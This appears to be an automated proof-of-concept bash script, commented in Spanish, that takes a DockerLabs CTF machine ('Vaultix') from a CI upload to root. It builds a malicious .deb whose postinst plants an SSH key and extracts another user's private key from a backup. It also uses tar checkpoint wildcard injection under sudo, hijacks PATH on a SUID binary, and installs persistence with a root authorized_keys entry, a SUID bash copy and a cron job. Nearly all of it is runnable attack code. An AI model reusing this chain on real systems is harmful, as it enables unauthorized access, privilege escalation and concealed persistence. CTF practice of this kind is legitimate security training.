#!/usr/bin/env bash
# PoC automatizado - Vaultix (DockerLabs) - cadena completa hasta root
# Uso: ./pwn_vaultix.sh [TARGET_IP] [CONTAINER_NAME]
# Requisitos en host: ssh, ssh-keygen, dpkg-deb, docker (o curl con IPv6 hacia el contenedor)
set -euo pipefail

TARGET="${1:-172.17.0.2}"
CONTAINER="${2:-vaultix_container}"
VHOST="vigilis-secure.vaultix.es"
CREDS="repobot:V4ult1x_C1_2026!"
WORKDIR="$(mktemp -d /tmp/vaultix_poc.XXXXXX)"
KEY="$WORKDIR/id_ctf"
SSH_OPTS=(-i "$KEY" -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=8 -o LogLevel=ERROR)

cleanup(){ rm -rf "$WORKDIR"; }
trap cleanup EXIT

log(){ printf '\n[%s] %s\n' "$(date +%H:%M:%S)" "$*"; }
ok(){  printf '[+] %s\n' "$*"; }
err(){ printf '[!] %s\n' "$*" >&2; }

need(){ command -v "$1" >/dev/null 2>&1 || { err "Falta comando: $1"; exit 1; }; }
need ssh; need ssh-keygen; need dpkg-deb

log "Objetivo: $TARGET  contenedor: $CONTAINER"
log "Generando clave SSH temporal"
ssh-keygen -t ed25519 -f "$KEY" -N '' -q
PUB="$(cat "${KEY}.pub")"

# --- 1) Construir .deb malicioso (supply-chain / postinst RCE) ---
log "Construyendo paquete .deb malicioso (postinst inyecta clave SSH en d4fl0n)"
mkdir -p "$WORKDIR/pkg/DEBIAN"
cat > "$WORKDIR/pkg/DEBIAN/control" << EOF
Package: vaultix-poc
Version: 1.0
Section: utils
Priority: optional
Architecture: all
Maintainer: rt2
Description: poc
EOF
cat > "$WORKDIR/pkg/DEBIAN/postinst" << EOF
#!/bin/bash
# Se ejecuta como d4fl0n por ci-validate-packages.sh (cron cada minuto)
mkdir -p /home/d4fl0n/.ssh
echo '$PUB' >> /home/d4fl0n/.ssh/authorized_keys
chmod 700 /home/d4fl0n/.ssh
chmod 600 /home/d4fl0n/.ssh/authorized_keys
chown -R d4fl0n:d4fl0n /home/d4fl0n/.ssh
EOF
chmod 755 "$WORKDIR/pkg/DEBIAN/postinst"
dpkg-deb --build "$WORKDIR/pkg" "$WORKDIR/pwn.deb" >/dev/null

# --- 2) Subir .deb al endpoint CI (vhost IPv6-only) ---
log "Subiendo .deb a http://[::1]/incoming/upload.php (Host: $VHOST)"
UPLOAD_OK=0

# Via real: IPv6 directo (cuando el contenedor tiene dirección IPv6 global/ruteable)
if command -v curl >/dev/null 2>&1; then
  # intento por IPv6 link-local/global no conocido desde host; se deja como camino real
  :
fi

# Via lab (bridge Docker sin IPv6): ejecutamos el POST desde dentro del contenedor
if docker exec "$CONTAINER" sh -c 'true' >/dev/null 2>&1; then
  docker cp "$WORKDIR/pwn.deb" "$CONTAINER:/tmp/pwn.deb" >/dev/null
  RESP=$(docker exec "$CONTAINER" php -r '
    $boundary="----CTF";
    $file=file_get_contents("/tmp/pwn.deb");
    $body="------CTF\r\nContent-Disposition: form-data; name=\"package\"; filename=\"pwn.deb\"\r\nContent-Type: application/octet-stream\r\n\r\n".$file."\r\n------CTF--\r\n";
    $c=stream_context_create(["http"=>["method"=>"POST",
      "header"=>"Host: vigilis-secure.vaultix.es\r\nAuthorization: Basic ".base64_encode("repobot:V4ult1x_C1_2026!")."\r\nContent-Type: multipart/form-data; boundary=----CTF\r\nContent-Length: ".strlen($body)."\r\n",
      "content"=>$body]]);
    echo @file_get_contents("http://[::1]/incoming/upload.php", false, $c);
  ' 2>/dev/null || true)
  echo "    respuesta: ${RESP:-<vacia>}"
  [[ "$RESP" == *"queued for validation"* ]] && UPLOAD_OK=1
fi

if [[ "$UPLOAD_OK" -ne 1 ]]; then
  err "No se pudo subir el paquete. Verifica que el contenedor '$CONTAINER' esté activo."
  exit 1
fi
ok "Paquete en cola. Esperando ejecución del cron de d4fl0n (cada minuto)..."

# --- 3) Esperar shell como d4fl0n ---
D4F=0
for i in $(seq 1 90); do
  if ssh "${SSH_OPTS[@]}" "d4fl0n@${TARGET}" 'echo ok' >/dev/null 2>&1; then D4F=1; break; fi
  sleep 2
done
[[ "$D4F" -eq 1 ]] || { err "No se obtuvo acceso SSH como d4fl0n (timeout)."; exit 1; }
ok "Acceso SSH como d4fl0n conseguido"
log "d4fl0n: id + user.txt"
ssh "${SSH_OPTS[@]}" "d4fl0n@${TARGET}" 'id; echo "FLAG_USER=$(cat ~/user.txt 2>/dev/null)"'

# Enumeracion de escalada con linpeas (opcional: RUN_LINPEAS=1 ./pwn_vaultix.sh)
if [[ "${RUN_LINPEAS:-0}" == "1" && -f /usr/share/peass/linpeas/linpeas.sh ]]; then
  log "Ejecutando linpeas.sh como d4fl0n (evidencia Hallazgos/linpeas_d4fl0n.txt)"
  scp -q "${SSH_OPTS[@]}" /usr/share/peass/linpeas/linpeas.sh "d4fl0n@${TARGET}:/tmp/linpeas.sh"
  ssh "${SSH_OPTS[@]}" "d4fl0n@${TARGET}" 'bash /tmp/linpeas.sh' > "$(dirname "$0")/linpeas_d4fl0n.txt" 2>&1 || true
  ok "linpeas guardado"
fi

# --- 4) Lateral d4fl0n -> mario (backup legible por grupo sysbackup) ---
log "Extrayendo backup legado con clave SSH de mario (grupo sysbackup)"
ssh "${SSH_OPTS[@]}" "d4fl0n@${TARGET}" 'cat /var/backups/legacy-migration/mario_home.tar.gz' > "$WORKDIR/mario_home.tar.gz"
tar -xzf "$WORKDIR/mario_home.tar.gz" -C "$WORKDIR"
chmod 600 "$WORKDIR/mario_home/.ssh/id_rsa"
ok "Clave de mario extraída"

log "mario: id"
ssh -i "$WORKDIR/mario_home/.ssh/id_rsa" -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o LogLevel=ERROR "mario@${TARGET}" 'id'

# --- 5) mario -> mikisbd (tar wildcard injection via sudo NOPASSWD) ---
log "Abusando sudo (mikisbd) NOPASSWD + tar wildcard injection en /home/mikisbd/data"
ssh -i "$WORKDIR/mario_home/.ssh/id_rsa" -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o LogLevel=ERROR "mario@${TARGET}" "PUB='$PUB' bash -s" << 'REMOTE'
rm -f /home/mikisbd/data/* '/home/mikisbd/data/--checkpoint=1' '/home/mikisbd/data/--checkpoint-action=exec=sh run.sh' 2>/dev/null || true
cat > /home/mikisbd/data/run.sh << SH
#!/bin/bash
mkdir -p /home/mikisbd/.ssh
echo '$PUB' > /home/mikisbd/.ssh/authorized_keys
chmod 700 /home/mikisbd/.ssh
chmod 600 /home/mikisbd/.ssh/authorized_keys
SH
chmod +x /home/mikisbd/data/run.sh
printf -- '--checkpoint=1\n' > '/home/mikisbd/data/--checkpoint=1'
printf -- '--checkpoint-action=exec=sh run.sh\n' > '/home/mikisbd/data/--checkpoint-action=exec=sh run.sh'
sudo -u mikisbd /usr/local/bin/backup-mikisbd.sh
REMOTE
ok "Payload de tar checkpoint plantado y backup ejecutado"

log "mikisbd: id"
ssh "${SSH_OPTS[@]}" "mikisbd@${TARGET}" 'id'

# --- 6) mikisbd -> root (SUID vaultix-status PATH hijack) ---
log "Abusando SUID root /usr/local/bin/vaultix-status (system(\"service ...\") sin ruta absoluta)"
ssh "${SSH_OPTS[@]}" "mikisbd@${TARGET}" 'bash -s' << 'REMOTE'
mkdir -p /tmp/p
cat > /tmp/p/service << 'S'
#!/bin/bash
cp /bin/bash /tmp/rootbash && chmod 4755 /tmp/rootbash
cat /root/root.txt > /tmp/rootflag.txt && chmod 644 /tmp/rootflag.txt
S
chmod +x /tmp/p/service
export PATH=/tmp/p:$PATH
/usr/local/bin/vaultix-status >/dev/null 2>&1 || true
echo "==="
ls -la /tmp/rootbash /tmp/rootflag.txt
echo "==="
/tmp/rootbash -p -c 'id; echo "FLAG_ROOT=$(cat /root/root.txt)"'
REMOTE

log "Persistencia CTF: clave root + SUID /tmp/rootbash + cron de mantenimiento"
# Nota: /etc/ssh/sshd_config tiene PermitRootLogin no, por lo que el acceso root
# persistente se mantiene con /tmp/rootbash (SUID) y cron, no por SSH directo root.
ssh "${SSH_OPTS[@]}" "mikisbd@${TARGET}" "PUB='$PUB' /tmp/rootbash -p -c '
  mkdir -p /root/.ssh
  echo \"\$PUB\" >> /root/.ssh/authorized_keys
  chown root:root /root/.ssh/authorized_keys
  chmod 700 /root/.ssh; chmod 600 /root/.ssh/authorized_keys
  printf \"* * * * * root if [ ! -u /tmp/rootbash ]; then cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash; fi\\n\" > /etc/cron.d/vaultix-poc
  chmod 644 /etc/cron.d/vaultix-poc
'"
ok "Persistencia instalada (clave en /root/.ssh +cron /etc/cron.d/vaultix-poc)"
ssh "${SSH_OPTS[@]}" "mikisbd@${TARGET}" '/tmp/rootbash -p -c "echo ROOT_PERSISTENT=\$(id); cat /etc/cron.d/vaultix-poc"'

log "Pwn completo. Flags:"
ssh "${SSH_OPTS[@]}" "d4fl0n@${TARGET}" 'echo "USER: $(cat ~/user.txt)"'
ssh "${SSH_OPTS[@]}" "mikisbd@${TARGET}" '/tmp/rootbash -p -c "echo ROOT: \$(cat /root/root.txt)"'
